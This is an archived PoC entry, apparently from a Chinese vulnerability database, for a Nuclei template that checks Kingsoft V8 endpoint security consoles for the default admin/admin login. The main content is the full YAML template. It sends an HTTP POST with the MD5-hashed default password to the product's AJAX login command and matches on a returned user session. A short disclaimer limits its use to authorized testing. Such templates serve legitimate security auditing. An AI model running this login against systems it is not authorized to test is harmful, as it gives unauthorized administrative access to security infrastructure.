---
title: 'kingsoft-v8-default-login: Kingsoft 8 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Kingsoft v8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/kingsoft-v8-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ss8136InXdI_Kg5vLykZg-ypyRBpqYvubSfhHtxyX7ZKtaFUi9kE219LMCnI1Bj-A4PlEmy2S-P1XsiHwb4c6kY
references:
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Kingsoft_V8_Default_weak_password.json
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/kingsoft-v8-default-login.yaml
- https://github.com/FDlucifer/firece-fish/blob/main/pocs/vb_2021_0007_Kingsoft_V8_Default_Weak_Password.py
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/%E6%9C%8D%E5%8A%A1%E5%99%A8%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20%E9%BB%98%E8%AE%A4%E5%BC%B1%E5%8F%A3%E4%BB%A4%E6%BC%8F%E6%B4%9E.md
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/Kingsoft-default-login.yaml
- https://www.scribd.com/document/750003702/nykaa
---

# kingsoft-v8-default-login: Kingsoft 8 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ss8136InXdI_Kg5vLykZg-ypyRBpqYvubSfhHtxyX7ZKtaFUi9kE219LMCnI1Bj-A4PlEmy2S-P1XsiHwb4c6kY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kingsoft v8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kingsoft version 8 contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: kingsoft-v8-default-login

info:
  name: Kingsoft 8 - Default Login
  author: ritikchaddha
  severity: high
  description: Kingsoft version 8 contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://idc.wanyunshuju.com/aqld/2123.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: kingsoft,default-login,vuln

http:
  - raw:
      - |
        POST /inter/ajax.php?cmd=get_user_login_cmd HTTP/1.1
        Host: {{Hostname}}

        {"get_user_login_cmd":{"name":"{{username}}","password":"{{md5(password)}}"}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin
    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "ADMIN"
          - "userSession"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022059a8004926ad85e8f511d64718a9fcf455286dd2ca2e4aecb4dc88b4d7edf0d9022000c899619fd2f78b1877d5af1d48a477b401de4be747b7e57091a3ea38026ebe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kingsoft-v8-default-login-kingsoft-8-default-login.yaml`](../../pocs/2025/2025_kingsoft-v8-default-login-kingsoft-8-default-login.yaml)


## 参考链接

- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Kingsoft_V8_Default_weak_password.json
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/kingsoft-v8-default-login.yaml
- https://github.com/FDlucifer/firece-fish/blob/main/pocs/vb_2021_0007_Kingsoft_V8_Default_Weak_Password.py
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/%E6%9C%8D%E5%8A%A1%E5%99%A8%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20%E9%BB%98%E8%AE%A4%E5%BC%B1%E5%8F%A3%E4%BB%A4%E6%BC%8F%E6%B4%9E.md
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/Kingsoft-default-login.yaml
- https://www.scribd.com/document/750003702/nykaa
